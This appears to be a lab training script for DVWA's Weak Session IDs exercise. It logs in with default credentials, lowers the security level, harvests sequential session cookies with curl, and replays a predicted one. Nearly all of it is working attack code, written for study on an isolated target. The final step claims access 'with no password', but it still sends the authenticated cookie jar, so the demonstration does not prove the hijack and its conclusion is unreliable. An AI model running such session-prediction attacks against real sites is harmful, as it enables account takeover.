#!/usr/bin/env bash
# Scenario 05 — Authentication / Weak Session IDs attack (training target only)
# Set TARGET to your DVWA base URL before running. Placeholders only.
# Run only against your own isolated DVWA.
TARGET="http://TARGET_IP/dvwa"
J="$(mktemp)"

# 0) Authenticate, then set the security level to low (stored server-side in the
#    session — a 'security=low' cookie alone does NOT change it).
T=$(curl -s -c "$J" "$TARGET/login.php" | grep -oP "user_token' value='\K[0-9a-f]+")
curl -s -b "$J" -c "$J" --data-urlencode "username=admin" --data-urlencode "password=password" \
  --data-urlencode "user_token=$T" --data "Login=Login" "$TARGET/login.php" -o /dev/null -L
S=$(curl -s -b "$J" -c "$J" "$TARGET/security.php" | grep -oP "user_token' value='\K[0-9a-f]+")
curl -s -b "$J" -c "$J" --data "security=low" --data "seclev_submit=Submit" \
  --data-urlencode "user_token=$S" "$TARGET/security.php" -o /dev/null -L

# 1) Harvest tokens — each POST to the weak_id generator mints a new dvwaSession
#    value; capture it from the Set-Cookie response header.
echo "[*] Harvesting dvwaSession tokens..."
for i in $(seq 1 12); do
  curl -s -i -b "$J" --data "Submit=Generate" "$TARGET/vulnerabilities/weak_id/" \
    | grep -i "Set-Cookie: dvwaSession"
done

# 2) Confirm predictability — at low the values are a simple counter (1,2,3,...),
#    so the next valid token is guessable.

# 3) Predict & replay — forge the next dvwaSession value and reuse it to reach an
#    authenticated page with no password (session prediction / hijack).
NEXT="13"   # predicted next session id
echo "[*] Replaying forged dvwaSession=$NEXT"
curl -s -o /dev/null -w "%{http_code}\n" \
  -b "$J" -b "dvwaSession=$NEXT" "$TARGET/vulnerabilities/weak_id/"
